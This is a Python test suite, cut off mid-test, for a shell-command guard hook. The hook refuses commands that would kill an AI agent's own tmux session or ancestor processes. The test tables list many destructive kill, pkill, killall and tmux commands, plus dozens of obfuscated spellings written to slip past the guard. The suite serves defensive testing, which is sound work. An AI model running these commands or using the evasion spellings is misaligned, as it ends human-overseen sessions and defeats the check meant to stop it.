"""T-6925: the guard refuses (category system) the shell commands that end the session it guards: a tmux kill-server on
the lead's or the user's default server, a kill-session/window/pane naming the lead's own, and a kill, pkill or
killall that would signal an ancestor of the hook. 2026-11-26 09:37: a "test server" `tmux kill-server` inside tmux
ended the lead, since $TMUX wins over TMUX_TMPDIR. A private socket, a child's pid and an unrelated pattern pass.

No test here sends a signal or runs tmux: the hook's ancestors, its tmux env and tmux's target lookup are seams."""
import atexit
import os
import pwd
import shutil
import socket
import subprocess
import tempfile
import time
from unittest import mock

from helpers import PLUGIN
from test_guard import GuardCase

import fmguard as g

REAL_ANCESTORS = getattr(g, "_ancestors", None)  # saved before GuardCase.run patches it for every guard test
REAL_LEAD_ENV = getattr(g, "_lead_env", None)
REAL_TMUX_IDS = getattr(g, "_tmux_ids", None)

UID = os.getuid()
USER = pwd.getpwuid(UID).pw_name
PRIV = tempfile.mkdtemp(prefix="zq-tmux-")  # private sockets the tests name exist: a path not yet a socket is refused
atexit.register(shutil.rmtree, PRIV, True)
SOCKS = []  # the guard reads a path as a server only while it is a socket: bound here, closed at exit (LIFO, first)
atexit.register(lambda: [s.close() for s in SOCKS])
for _name in ("t", "test", "s", os.path.join(f"tmux-{UID}", "default")):
    os.makedirs(os.path.dirname(os.path.join(PRIV, _name)), exist_ok=True)
    SOCKS.append(socket.socket(socket.AF_UNIX))
    SOCKS[-1].bind(os.path.join(PRIV, _name))
LEAD_SOCK = f"/tmp/tmux-{UID}/default"
LEAD_ENV = {"TMUX": f"{LEAD_SOCK},694885,0", "TMUX_PANE": "%0"}
LEAD = ("$0", "@0", "%0")
TARGETS = {"%0": LEAD, "lead": LEAD, "lead:0": LEAD, "$0": LEAD, "@0": LEAD, "lead:1": ("$0", "@1", "%3"),
           "%3": ("$0", "@1", "%3"), "%1": ("$0", "@0", "%1"), "other": ("$1", "@5", "%7"), "broken": None}


def fake_ids(sock, target):
    """tmux's answer on the lead's server: () is "can't find", None a lookup that failed."""
    if os.path.realpath(sock) != os.path.realpath(LEAD_SOCK):
        return ()
    return TARGETS.get(target, ())


class HostCase(GuardCase):
    def setUp(self):
        super().setUp()
        self.anc = (g._Proc(695143, 694886, 695143, 694886, "claude", "claude --continue"),
                    g._Proc(694886, 694885, 694886, 694886, "bash", "-bash"),
                    g._Proc(694885, 1, 694885, 694885, "tmux: server", "tmux new-session -s 0"))
        for name, value in (("_lead_env", lambda: dict(LEAD_ENV)), ("_ancestors", lambda: self.anc),
                            ("_tmux_ids", fake_ids)):
            p = mock.patch.object(g, name, value)
            p.start()
            self.addCleanup(p.stop)

    def guard(self, cmd):  # no str.format: ${PPID} and %0 are shell text here
        return g.check("Bash", {"command": cmd}, self.ctx())

    def table(self, refuse, allow):
        for cmd in refuse:
            with self.subTest(refuse=cmd):
                self.assertBlocked(self.guard(cmd), "system", cmd)
        for cmd in allow:
            with self.subTest(allow=cmd):
                r = self.guard(cmd)
                self.assertIsNone(r, f"{cmd}: {r}")


class ReviewFixes(HostCase):
    def test_shell_exit_status_after_an_interpreter_is_a_builtin(self):
        for cmd in ("python3 backfill.py && exit 3", "python3 report.py || exit 1"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self.guard(cmd))

    def test_pgrep_long_options_are_read_by_a_unique_prefix(self):
        # T-7479 review: getopt_long takes --sig for --signal; the 9 is its value, not the pattern
        _, _, pat, sig = g._pgrep_args(["--sig", "9", "claude"])
        self.assertEqual((pat, sig), ("claude", "9"))
        flags, _, _, _ = g._pgrep_args(["--fu", "claude"])
        self.assertIn("f", flags)
        self.table(refuse=("pkill --sig 9 claude",), allow=())

    def test_a_source_file_on_the_lead_server_is_refused_and_a_private_one_passes(self):
        # T-7479 review: the file's commands run on the server; a kill-server in it is unread
        self.table(refuse=("tmux source-file /tmp/k", f"tmux -S {LEAD_SOCK} source-file /tmp/k"),
                   allow=(f"tmux -S {PRIV}/t source-file /tmp/k",))

    def test_a_home_set_on_the_tmux_command_itself_is_the_tilde_home(self):
        # T-7479 review: HOME=... before tmux changes what ~ names in -S
        self.table(refuse=(f"HOME=/tmp/tmux-{UID} tmux -S ~/default kill-server",), allow=())

    def test_a_pid_file_the_line_may_write_first_is_refused(self):
        # T-7479 review: the pids are read now; a line that writes the file (or chains) may change them before pkill
        other = os.path.join(PRIV, "zq-w.pid")
        self.table(refuse=(f"echo 695143 > {other}; pkill -F {other}", f"cp /dev/null {other}; pkill -F {other}"),
                   allow=())


class KillServer(HostCase):
    def test_a_kill_server_on_the_lead_or_default_server_is_refused_and_a_private_socket_passes(self):
        self.table(refuse=(
            "tmux kill-server",
            "TMUX= tmux kill-server",  # empty: the default socket, the user's own server
            "env TMUX= tmux kill-server",
            "TMUX_TMPDIR=/tmp/x tmux kill-server",  # the 09:37 crash: $TMUX wins over TMUX_TMPDIR
            "export TMUX_TMPDIR=/tmp/x; tmux kill-server",
            f"tmux -S {LEAD_SOCK} kill-server",
            "tmux -L default kill-server",
            "tmux kill-ser",  # tmux takes a unique prefix
            "tmux new -d -s x \\; kill-server",
            "tmux new -d -s x ';' kill-server",
            'bash -c "tmux kill-server"',
            "sudo tmux kill-server",
            "tmux -S $ZQ_SOCK kill-server",  # a socket it can't read could be the lead's
            "tmux -S default kill-server",  # a relative socket is read against the hook's folder, not the command's
            f"cd /tmp/tmux-{UID} && tmux -S default kill-server",  # the lead's default server
            f"ln -s /tmp/tmux-{UID}/default /tmp/t; tmux -S /tmp/t kill-server",  # T-6925 review: a link the line makes first
            f"export HOME=/tmp/tmux-{UID}; tmux -S ~/default kill-server",  # T-6925 review: ~ is the line's HOME, not the hook's
            f"eval 'export HOME=/tmp/tmux-{UID}'; tmux -S ~/default kill-server",  # round 2: eval sets HOME out of sight
            f"env ln -s /tmp/tmux-{UID}/default /tmp/t; tmux -S /tmp/t kill-server",  # round 2: a wrapper hides the link
            f"command ln -s /tmp/tmux-{UID}/default /tmp/t; tmux -S /tmp/t kill-server",
            f"tmux -S {PRIV}/nosuch kill-server",  # T-6925 review: a socket not made yet may be a link made later
        ), allow=(
            f"env -u TMUX tmux -S {PRIV}/t kill-server",
            f"tmux -S {PRIV}/test kill-server",
            f"tmux -S {PRIV}/t kill-server",
            f"S={PRIV}/t; tmux -S $S kill-server",
            f"env -u TMUX TMUX_TMPDIR={PRIV} tmux kill-server",  # the default socket under a private TMUX_TMPDIR
            "tmux list-sessions",
            "tmux display-message -p '#S'",
            "git commit -m 'never run tmux kill-server'",  # a mention runs nothing
        ))
        for cmd in ("tmux kill-server", "TMUX_TMPDIR=/tmp/x tmux kill-server"):  # the reason names the lead's server
            blk = self.guard(cmd)
            self.assertBlocked(blk, "system", cmd)
            self.assertIn("the lead's own tmux server", blk.detail)

    def test_what_env_takes_away_in_a_text_is_gone_for_tmux(self):  # T-16043: the text is one word typed: the -u in it went unseen
        private = f"env -u TMUX TMUX_TMPDIR={PRIV}"
        self.table(refuse=(
            f"{private} env -S '-u TMUX_TMPDIR tmux kill-server'",
            f"{private} env -S '-u TMUX_TMPDIR nice -n 5 tmux kill-server'",
            f"{private} env -S'-i tmux kill-server'",
            f"{private} env -S 'TMUX_TMPDIR=/tmp tmux kill-server'",
            f"{private} env -S \"-u TMUX_TMPDIR tmux run-shell 'tmux kill-server'\"",
            f"T=$(which tmux); {private} env -S \"-u TMUX_TMPDIR $T kill-server\"",
            f"cp \"$(command -v tmux)\" ./zt; {private} timeout 5 env -S '-u TMUX_TMPDIR ./zt kill-server'",
            f"cp \"$(command -v tmux)\" ./zt; {private} timeout 5 env -S '-u TMUX_TMPDIR ./zt if-shell true kill-server'",
            *(f"{private} env {way} tmux kill-server" for way in (  # env's options in every spelling getopt takes
                "-i", "-vi", "-i0", "-iuA", "-vuTMUX_TMPDIR", "-C / -u TMUX_TMPDIR", "--chdir / -i", "--unset TMUX_TMPDIR", "--uns=TMUX_TMPDIR", "--ignore-env", "-")),
            *(f"{private} env {way} 'tmux kill-server'" for way in ("-iS", "-viS", "-i0S", "-vS -i -S", "-uTMUX_TMPDIR -S")),
        ), allow=(
            f"{private} env -v tmux kill-server",
            f"{private} env -vuA tmux kill-server",
            f"{private} env -vS 'tmux kill-server'",
            f"{private} tmux kill-server",
            f"{private} nice -n 5 tmux kill-server",
        ))

    def test_outside_tmux_the_default_server_is_still_the_users(self):
        with mock.patch.object(g, "_lead_env", lambda: {}):
            blk = self.guard("tmux kill-server")
            self.assertBlocked(blk, "system")
            self.assertIn("the user's default tmux server", blk.detail)
            self.assertIsNone(self.guard(f"tmux -S {PRIV}/test kill-server"))
            self.assertBlocked(self.guard("TMUX_TMPDIR=rel tmux kill-server"), "system")  # read against the hook's folder


class KillOwn(HostCase):
    def test_a_kill_naming_the_lead_session_window_or_pane_is_refused_and_another_passes(self):
        self.table(refuse=(
            "tmux killp",  # no -t: the current pane is the lead's
            "tmux kill-pane",
            "tmux kill-pane -t %0",
            "tmux kill-session -t lead",
            "tmux kill-session -a",  # every other session on the user's server
            "tmux kill-session -a -t other",
            "tmux kill-window",
            "tmux kill-window -t %1",  # a pane in the lead's window names that window
            "tmux kill-session -t broken",  # a lookup that failed is refused, not guessed
            "tmux kill-session -t $ZQ_T",  # a name no environment sets
            "tmux -L default kill-session -t lead",
            "tmux rename-session -t lead other \\; kill-session -t other",  # an earlier command renames the name
            "tmux rename-session -t lead other; tmux kill-session -t other",
        ), allow=(
            "tmux kill-pane -t other",
            "tmux kill-pane -t %1",  # another pane in the lead's window
            "tmux kill-window -t lead:1",
            "tmux kill-session -t nosuch",
            f"tmux -S {PRIV}/t kill-session -t lead",
            f"env -u TMUX tmux -S {PRIV}/t kill-session",
            "tmux respawn-pane -k -t other",
            "tmux unlink-window -k -t lead:0",  # the request names kill-session/window/pane, not these
            "tmux respawn-pane -k",
            "tmux respawnw -k -t lead",
            "tmux unlink-window -t lead:0",  # no -k: the window lives on in its other session
            "tmux respawn-pane -t %1",
        ))

    def test_without_a_pane_the_lead_session_comes_from_the_tmux_env_field(self):
        # T-6925 review: TMUX_PANE unset or unreadable, the lead's session is the third field of $TMUX
        with mock.patch.object(g, "_lead_env", lambda: {"TMUX": LEAD_ENV["TMUX"]}):
            self.table(refuse=("tmux kill-session -t lead", "tmux kill-window -t lead:1", "tmux kill-session"),
                       allow=("tmux kill-session -t other",))


class Ancestor(HostCase):
    def test_a_signal_to_an_ancestor_is_refused_and_one_to_a_child_or_a_stranger_passes(self):
        self.table(refuse=(
            "kill -9 695143", "kill 694886", "kill $PPID", "kill ${PPID}", "kill -TERM $PPID",
            "kill -- -694886", "kill -9 -695143", "kill -9 -1", "kill -s KILL 694885",
            "sudo kill -9 695143", "command kill $PPID", "nohup kill 695143", "timeout 5 kill 695143",
            "bash -c 'kill -9 $PPID'", "/bin/kill claude",
            "pkill -f claude", "pkill claude", "pkill tmux", "pkill bash", "pkill -9 -x bash", "pkill -i CLAUDE",
            f"pkill -u {USER}", f"pkill -U {UID}", "pkill -P 694886", "pkill -s 694886", "pkill -g $PPID",
            "pkill -v app", "pkill -f 'claude --cont'",
            "killall claude", "killall -9 bash", "killall -r 'cl.*de'", f"killall -u {USER}", "killall5", "killall5 -9",
            "pidof claude | xargs kill", "pgrep -f claude | xargs -r kill -9",
            "kill $(pgrep claude)", 'kill -9 "$(pgrep -f claude)"', "kill `pidof tmux`",
            "for p in $(pgrep claude); do kill $p; done", "P=$PPID; kill $P", "kill $(ps -o ppid= -p $$)",
            "ps aux | grep claude | awk '{print $2}' | xargs kill",
            "ps -e -o pid=,comm= | grep cla | awk '{print $1}' | xargs kill",  # T-6925 review: a grep that matches claude sifts nothing
            "ps aux | grep -i CLAUDE | awk '{print $2}' | xargs kill",  # round 2: -i makes the lowercase lead line a match
            "ps aux | grep -i Tmux | awk '{print $2}' | xargs kill",
            "loginctl terminate-user x", "loginctl kill-session 3",
            "loginctl -H box terminate-user x",  # T-7479: -H's value is not the verb
            "pkill -A -f claude",  # T-7479: -A spares only the pkill's own ancestors, not the lead of an orphaned one
        ), allow=(
            "pkill -x app", "pkill -f 'fm ui --json'", "pkill -f 'tmux -S /tmp/t'",
            "pkill -P 12345", "pkill -P $$ -f worker", "pkill -0 claude", "pkill -CONT tmux",
            "kill %1", "kill $$", "kill $!", "kill $BASHPID", "kill -0 695143", "kill -CONT 695143",
            "kill -s 0 694886", "kill -WINCH 694886", "kill 12345", "kill -9 12345 23456",
            "kill -l", "kill -l 9", "killall -l", "killall app", "killall -0 claude",
            "pgrep app | xargs kill", "kill $(pgrep -P $$)", "kill $(pgrep -f myserver)", "pgrep -f claude",
            "pidof app | xargs kill", "ps aux | grep '[s]erver' | awk '{print $2}' | xargs kill",
            "ps -e -o pid=,comm= | grep '[s]erver' | awk '{print $1}' | xargs kill",
            "loginctl list-sessions", "echo kill $PPID",
        ))

    def test_kill_zero_signals_the_shells_own_group_so_it_is_refused_when_the_session_shares_it(self):
        # T-6925 review: kill 0 and kill -- -0 reach the shell's process group, which holds claude when they share one
        with mock.patch.object(g.os, "getpgrp", lambda: 695143):
            self.table(refuse=("kill 0", "kill -- 0", "kill -- -0"), allow=())
        with mock.patch.object(g.os, "getpgrp", lambda: 1):
            self.table(refuse=(), allow=("kill 0", "kill -- -0"))

    def test_the_real_proc_walk_reads_a_parent_chain(self):
        if os.getppid() == 1:
            self.skipTest("no parent to read")
        g._ancestors_of.cache_clear()
        real = REAL_ANCESTORS()
        self.assertTrue(real)
        for child, parent in zip(real, real[1:]):
            self.assertEqual(child.ppid, parent.pid, real)
        self.assertNotIn(1, [p.pid for p in real])
        self.anc = real
        self.assertBlocked(self.guard(f"kill -9 {real[0].pid}"), "system")
        self.assertIsNone(self.guard(f"kill -0 {real[0].pid}"))


class Unliftable(HostCase):
    def test_no_grant_lifts_a_host_kill_and_the_message_names_the_safe_way(self):
        for cmd in ("tmux kill-server", "tmux kill-pane", "kill -9 695143", "pkill -f claude", "killall claude",
                    "killall5", "loginctl terminate-user x"):
            with self.subTest(cmd=cmd):
                blk = g.check("Bash", {"command": cmd}, self.ctx(allow=("system",)))  # a self-grant changes nothing
                self.assertBlocked(blk, "system", cmd)
                self.assertTrue(blk.detail.endswith(g.HOST_KILL_MARK), blk.detail)
                out = g.message(blk, self.ctx())
                self.assertIn("no grant lifts", out)
                self.assertNotIn("--allow", out)
                self.assertIn("env -u TMUX tmux -S", out)
        self.assertIsNone(g.check("Bash", {"command": "crontab -l"}, self.ctx(allow=("system",))))  # other system grants lift


class Backtrack(HostCase):
    def test_a_pattern_that_could_backtrack_for_minutes_is_refused_at_once(self):
        import time
        for cmd in ("pkill -f '(a+)+$'", "pkill -x '(.*)*zq'", "killall -r '(x|x)*y'", "pkill -f '(zq)\\1'"):
            with self.subTest(cmd=cmd):
                t = time.perf_counter()
                blk = self.guard(cmd)
                self.assertLess(time.perf_counter() - t, 1.0)
                self.assertBlocked(blk, "system", cmd)
                self.assertIn("bounded time", blk.detail)
        self.assertIsNone(self.guard("pkill -f " + "z" * 201))  # T-7479: a long literal is no reason to refuse it
        blk = self.guard("pkill -f 'claude**'")  # T-7479: POSIX accepts a repeated star; Python's re doesn't: refused, not literal
        self.assertBlocked(blk, "system")
        self.assertIsNone(self.guard("pkill -P $$ -f '(a+)+$'"))  # its own children: no ancestor to match
        self.assertIsNone(self.guard("pkill -f 'a.*b.*c.*d'"))  # three unbounded repeats run in the time box; no name fits
        self.assertIsNone(self.guard("pkill -f 'python.*server'"))

    def test_bounded_repeats_that_backtrack_run_in_a_time_box_and_read_as_matching(self):
        import re
        import time
        slow = ".{0,40}" * 12 + "X"  # no * or + and no repeated group: only the clock catches it
        t = time.perf_counter()
        blk = self.guard(f"pkill -f '{slow}'")
        self.assertLess(time.perf_counter() - t, 2.0)
        self.assertBlocked(blk, "system")
        self.assertTrue("time box" in blk.detail or "bounded time" in blk.detail, blk.detail)
        self.assertEqual(g._rx_hit(re.compile(slow), "claude --resume 0123 --model m " * 3, budget=0.05), "slow")
        self.assertIs(g._rx_hit(re.compile("cl.ude"), "claude"), True)
        self.assertIs(g._rx_hit(re.compile("zq"), "claude", full=True), False)
        # T-6925 review: a match past the first 4096 characters of a long argv (the lead's brief) still counts
        self.assertTrue(g._rx_hit(re.compile("needle"), "a" * 5000 + "needle"))
        self.assertIs(g._rx_hit(re.compile("zq"), "a" * 5000), False)

    def test_the_time_box_keeps_an_outer_timer_and_off_the_main_thread_a_repeat_heavy_pattern_is_refused(self):
        import re
        import signal
        import threading
        fired = []

        def mine(*_):
            fired.append(1)
        old = signal.signal(signal.SIGALRM, mine)
        self.addCleanup(signal.signal, signal.SIGALRM, old)
        self.addCleanup(signal.setitimer, signal.ITIMER_REAL, 0)
        signal.setitimer(signal.ITIMER_REAL, 30)
        g._rx_hit(re.compile(".{0,40}" * 12 + "X"), "claude --resume 0123 " * 3, budget=0.05)
        left = signal.getitimer(signal.ITIMER_REAL)[0]
        self.assertTrue(0 < left <= 30, left)  # the caller's alarm still runs, less the time spent
        self.assertIs(signal.getsignal(signal.SIGALRM), mine)  # its own handler is gone again
        self.assertEqual(fired, [])
        got = []
        th = threading.Thread(target=lambda: got.append(g._user_rx(".{0,40}" * 12 + "X", False)))
        th.start()
        th.join(5)
        self.assertEqual(got, [None])  # no SIGALRM off the main thread: refused unread, never run unbounded

    def test_off_the_main_thread_a_text_past_4096_characters_is_slow_and_a_short_one_is_run(self):
        # T-7479: with no clock off the main thread, a long text is read as "slow" (a hit), a short one is matched
        import re
        import threading
        got = []
        th = threading.Thread(target=lambda: got.append((g._rx_hit(re.compile("needle"), "x" * 5000 + "needle"),
                                                         g._rx_hit(re.compile("needle"), "a needle"))))
        th.start()
        th.join(5)
        self.assertEqual(got, [("slow", True)])

    def test_a_pid_file_is_read_now_and_refused_when_it_names_the_lead_or_cannot_be_read(self):
        # T-7479: pkill -F reads the pids in a file; the hook reads it now: an ancestor's pid, or a file it can't read, is refused
        named = os.path.join(PRIV, "zq-lead.pid")
        other = os.path.join(PRIV, "zq-other.pid")
        with open(named, "w") as f:
            f.write("695143\n")
        with open(other, "w") as f:
            f.write("12345\n")
        # T-7479 review: the file is read at hook time but the pkill runs later (a process may rewrite it), so every -F is refused
        self.table(refuse=(f"pkill -F {named} -f zq", f"pkill -F {PRIV}/zq-nosuch.pid -f claude", f"pkill -F {other}",
                           "pkill -F zq.pid", "echo $PPID > /tmp/zq-pp; pkill -F /tmp/zq-pp -f claude"),
                   allow=())

    def test_review_t7479_pattern_and_option_forms_are_read_as_the_tools_read_them(self):
        # T-7479 review: \< \> are glibc word anchors; pkill/pgrep/killall take any unique prefix of a long option
        # A bare pgrep kills nothing: its pattern forms are checked where its pids feed a kill
        self.table(refuse=(r"pkill -f '\<claude\>'", r"kill $(pgrep -f '\<tmux\>')", r"killall -r '\<claude\>'",
                           "pkill --ful '^claude '", "kill $(pgrep --ful '^claude ')", "killall --regex '^claude$'",
                           "killall --reg '^claude$'", "pkill --ful 'claude --continue'"),
                   allow=("pkill --ful '^zq-nothing$'",))

    def test_review_t7479_a_pid_filled_in_by_a_non_pgrep_command_is_refused_even_with_the_word_on_the_line(self):
        # T-7479 review: pgrep/pidof named anywhere on the line (echo, a comment-like word) no longer passes an unknown pid
        self.table(refuse=("kill $(cat /tmp/zq); echo pgrep", "kill $(cat /tmp/zq); pgrep -f zq",
                           "kill $(pgrep -f zq; cat /tmp/zq)"),
                   allow=())

    def test_review_t7479_pidof_matches_a_path_query_by_its_name(self):
        # T-7479 review: procps pidof with a slash in the name matches the executable path; a path query is read by its name.
        # A bare pidof kills nothing, so each query here feeds a kill
        self.table(refuse=("kill $(pidof /usr/bin/claude)", "pidof /usr/bin/claude | xargs kill", "kill `pidof /tmp/tmux`"),
                   allow=("kill $(pidof /usr/bin/zq-nothing)",))

    def test_pidof_that_is_a_link_to_killall5_is_pidof_only_under_its_own_name(self):
        # T-15211: Debian's and Ubuntu's pidof is a link to killall5, which picks what it does by the name it is called by
        with tempfile.TemporaryDirectory() as d:
            for name in ("killall5", "pkill"):
                open(os.path.join(d, name), "w").close()
                os.chmod(os.path.join(d, name), 0o755)
                os.mkdir(os.path.join(d, "to-" + name))
                os.symlink(os.path.join(d, name), os.path.join(d, "to-" + name, "pidof"))
            for folder, refuse, allow in (
                    ("to-killall5", ("exec -a x pidof -9", "env -a killall5 pidof -9", "bash -c 'exec -a x pidof -9'", "ARGV0=x pidof -9", "zsh -c 'export ARGV0=x; pidof -9'", "ARGV0=x zsh -c 'pidof -9'",
                                     "export ARGV0=x; zsh -c 'pidof -9'", "export AR''GV0=x; zsh -c 'pidof -9'",
                                     "sudo pidof -9", os.path.join(d, "to-killall5", "pidof") + " -9", "env '-S-a x pidof -9'",
                                     "env '-S-a killall5 pidof -9 -o 1'", "env '--split-string=-a x pidof -9'", "pidof -9", "pidof",
                                     "export $'\\x41RGV0=x'; zsh -c 'pidof -9'", "declare -x AR{G,}V0=x; pidof nginx",
                                     "n=ARG; export ${n}V0=x; zsh -c 'pidof nginx'", "printf -v x y; pidof nginx", ". ./f; pidof nginx",
                                     "BASH_CMDS[pidof]=/usr/bin/killall; pidof claude", "commands[pidof]=/usr/bin/killall; pidof claude",
                                     "shopt -s expand_aliases\nBASH_ALIASES[pidof]=killall\npidof claude", "path=/tmp/d; pidof claude",
                                     "path=(/tmp/d); pidof claude", "pidof() (killall claude); pidof claude",
                                     "for path in /tmp/d; do pidof claude; done", "path+=/tmp/d; pidof claude", "echo $((ARGV0=1)); pidof claude",
                                     "echo $[path=1]; pidof claude", "wait -p ARGV0; pidof claude", "bash --rcfile f -ic 'pidof claude'",
                                     "if true; then hash -p /usr/bin/killall pidof; fi; pidof claude", "for p in 1; do path=/tmp/d; done; pidof claude",
                                     "echo $P[path=1]; pidof claude", "P=x; test -v 'P[PATH=1]'; pidof claude", "pidof claude\npath=/tmp/d",
                                     "pidof x\n", "kill $(pidof /home/u/.local/share/claude/versions/2.1.50)", "pidof /usr/bin/zq-nothing",  # a path is matched by its file
                                     "pidof x\rpidof -9", "strace -e fault=all -p $(pidof nginx)"),
                     ("pidof zq-nothing", "if pidof nginx; then echo up; fi", "! pidof nginx",
                      "PID=$(pidof -s nginx); echo $PID", "while pidof cargo; do sleep 5; done", "pidof nginx; echo $?",
                      "pidof nginx >/dev/null 2>&1 || echo down", "pidof nginx | wc -w", "pidof nginx | xargs kill", "pidof nginx | xargs -r kill -TERM",
                      "strace -f -e trace=file -p $(pidof nginx)")),
                    ("to-pkill", ("pidof -f claude",), ())):
                with mock.patch.dict(os.environ, PATH=os.path.join(d, folder) + os.pathsep + os.environ["PATH"]):
                    self.table(refuse=refuse, allow=allow)

    def test_an_ssh_block_for_every_host_stands_while_it_only_says_how_to_connect(self):
        # T-15213: Ubuntu ships "Host *" in ssh_config, and every ssh to an address was read as one to this machine
        with tempfile.TemporaryDirectory() as home, mock.patch.dict(os.environ, {"HOME": home}):
            os.mkdir(os.path.join(home, ".ssh"))
            for said, far in (("Host *\n    SendEnv LANG LC_*\n    HashKnownHosts yes\n", True), ("Host *\n  ProxyCommand nc x 22\n", False),
                              ("Host *\n  HostName 127.0.0.1\n", False), ("Host 192.*\n  SendEnv X\nHost b\n  ProxyJump c\n", True),
                              ("Host 192.0.2.9\n  Port 2\n", False), ("Match all\n  SendEnv X\n", False), ("Host=*\n  ProxyJump c\n", False),
                              ("Host *\n  LocalCommand x\n", False), ("Host *\n  ControlPath /tmp/s\n", False),
                              # T-15210 review 11: what stands before the first Host is for every host; an Include may name more than one file
                              ("ProxyCommand nc x 22\nHost b\n  Port 2\n", False), ("ServerAliveInterval 5\nHost b\n  ProxyJump c\n", True),
                              ("Host !b 10.*\n  ProxyJump c\n", False), ("Include /etc/ssh/ssh_config.d/*.conf /tmp/mine\n", False),
                              ("Include /etc/ssh/ssh_config.d/mine\n", False), ("Host '*'\n  ProxyCommand nc x 22\n", False),
                              ("Host \"*\"\n  ProxyJump c\n", False), ("Host b\n  Port 2\n\"Host\" *\n  ProxyJump c\n", False)):
                with open(os.path.join(home, ".ssh", "config"), "w") as f:
                    f.write(said)
                with self.subTest(said=said):
                    self.assertIs(g._far_text(["u@192.0.2.9", "tmux ls"]), far)

    def test_a_word_the_shell_was_told_runs_another_program_is_read_as_that_program(self):
        # T-15224: bash's and zsh's command, alias and function tables give any word another program
        for line in ("BASH_CMDS[ls]=/usr/bin/killall; ls claude", "hash -p /usr/bin/killall ls; ls claude", "hash ls=/usr/bin/killall; ls claude",
                     "shopt -s expand_aliases\nalias ls=killall\nls claude", "shopt -s expand_aliases\nBASH_ALIASES[ls]=killall\nls claude",
                     "ls() { killall \"$@\"; }; ls claude", "zsh -c 'commands[ls]=/usr/bin/killall; ls claude'",
                     "zsh -c 'aliases[ls]=killall; eval ls claude'", "zsh -c 'functions[ls]=\"killall claude\"; ls'",
                     "printf -vBASH_CMDS[ls] %s /usr/bin/killall; ls claude", "printf -v 'BASH_CMDS[ls]' %s /usr/bin/killall; ls claude",
                     ": ${BASH_CMDS[ls]:=/usr/bin/killall}; ls claude", "zsh -c ': ${commands[ls]::=/usr/bin/killall}; ls claude'",
                     "zsh -c 'print -v \"commands[ls]\" /usr/bin/killall; ls claude'", "zsh -c 'nocorrect hash ls=/usr/bin/killall; ls claude'",
                     "zsh -c 'set -Aaliases ls killall; ls claude'", "zsh -c 'set -A commands ls /usr/bin/killall; ls claude'",
                     "X='-p /usr/bin/killall ls'; hash $X; ls claude", "read 'BASH_CMDS[ls]' <<< /usr/bin/killall; ls claude",
                     "n=BASH_CMDS; declare \"${n}[ls]=/usr/bin/killall\"; ls claude", "n=BASH_CMDS; read \"$n[ls]\" <<< /usr/bin/killall; ls claude",
                     "declare -n r=BASH_CMDS; r[ls]=/usr/bin/killall; ls claude", "declare $'BASH\\x5fCMDS[ls]=/usr/bin/killall'; ls claude",
                     "builtin hash -p /usr/bin/killall ls; ls claude",
                     "n=$'BASH\\x5fCMDS[ls]'; : ${!n:=/usr/bin/killall}; ls claude", "r=('BASH_CMDS[ls]'); : ${!r[0]:=/usr/bin/killall}; ls claude",
                     "zsh -c 'n=\"commands[ls]\"; : ${(P)n::=/usr/bin/killall}; ls claude'",
                     "declare -n r; r=BASH_CMDS; r[ls]=/usr/bin/killall; ls claude",
                     "declare -n r; for r in BASH_CMDS; do r[ls]=/usr/bin/killall; done; ls claude",
                     "export n='BASH_CMDS[ls]'; bash -c ': ${!n:=/usr/bin/killall}; ls claude'",
                     "n=BASH_; n+='CMDS[ls]'; : ${!n:=/usr/bin/killall}; ls claude", "n=BASH_; n+='CMDS[ls]'; : <<< ${!n:=/usr/bin/killall}; ls claude",
                     ": <<< ${BASH_CMDS[ls]:=/usr/bin/killall}; ls claude", ": <<E\n${BASH_CMDS[ls]:=/usr/bin/killall}\nE\nls claude",
                     "set -- 'BASH_CMDS[ls]'; : ${!#:=/usr/bin/killall}; ls claude",
                     ": ${BASH_CMDS[${x:-${y:-ls}}]:=/usr/bin/killall}; ls claude", ": ${x:- #} ${BASH_CMDS[ls]:=/usr/bin/killall}; ls claude",
                     ": <<< ${BASH_CMDS[${x:-${y:-ls}}]:=/usr/bin/killall}; ls claude", ": <<E\n${BASH_CMDS[${x:-${y:-ls}}]:=/usr/bin/killall}\nE\nls claude",
                     ": ${BASH_CMDS[${x:- ls}]:=/usr/bin/killall}; ls claude",
                     "echo \"'\"; : ${x:-\n#} ${BASH_CMDS[ls]:=/usr/bin/killall}; echo \"'\"; ls claude",
                     "zsh -c 'n=commands; : ${(P)n[${:-ls}]::=/usr/bin/killall}; ls claude'", "zsh -c ': ${~commands[ls]::=/usr/bin/killall}; ls claude'",
                     "zsh -c ': ${(s{x})commands[ls]::=/usr/bin/killall}; ls claude'", "declare -n r; for r in BASH_{CMDS,X}; do r[ls]=/usr/bin/killall; done; ls claude",
                     "declare -n r=x; for r in BASH_{CMDS,X}; do r[ls]=/usr/bin/killall; done; ls claude", "zsh -c ': ${(AA)=commands::=ls /usr/bin/killall}; ls claude'", "n=BASH_CMDS; wait -p \"$n[ls]\" 1; ls claude",
                     "zsh -c 'x=ls=/usr/bin/killall; hash \"$x\"; ls claude'", "zsh -c 'n=\"commands[ls]\"; : ${(P)~n::=/usr/bin/killall}; ls claude'",
                     "export n=commands; zsh -c 'set -A $n ls /usr/bin/killall; ls claude'",
                     "zsh -c 'n=commands; : ${(Ps.}.)n::=/usr/bin/killall}; ls claude'", "x='-p /usr/bin/killall ls'; hash \"$x\"; hash $x; ls claude",
                     "echo x\\\\\nhash -p /usr/bin/killall ls; ls claude", "declare -g -n r=x; for r in BASH_{CMDS,X}; do r[ls]=/usr/bin/killall; done; ls claude",
                     "declare -'n' \"r\"=x; for r in BASH_{CMDS,X}; do r[ls]=/usr/bin/killall; done; ls claude",
                     ": <<E\n${BASH_CM\\\nDS[ls]\\\n:=/usr/bin/killall}\nE\nls claude",
                     "zsh -c 'n=\"commands[ls]\"; : ${(Ps.).)n::=/usr/bin/killall}; ls claude'", "r=(x); i=(0); : ${!r[i[0]]:=/usr/bin/killall}; ls claude",
                     "n='BASH_CMDS[ls]'; : ${!n:=/usr/bin/killall}; ls claude", "n=BASH_CMDS; mapfile \"$n\" < f; ls claude"):
            with self.subTest(line=line):
                self.table(refuse=(line,), allow=())
        for line in ("export n=$'BASH\\x5fCMDS'; bash -c 'declare -n r=$n; r[ls]=/usr/bin/killall; ls claude'",
                     "n='BASH_CMDS[ls]'; printf -v \"$n\" /usr/bin/killall; ls claude", "n='BASH_CMDS[ls]'; read \"$n\" <<< /usr/bin/killall; ls claude",
                     "n=BASH_CMDS; declare -n r=$n; r[ls]=/usr/bin/killall; ls claude"):  # an older rule on computed names speaks first
            with self.subTest(line=line):
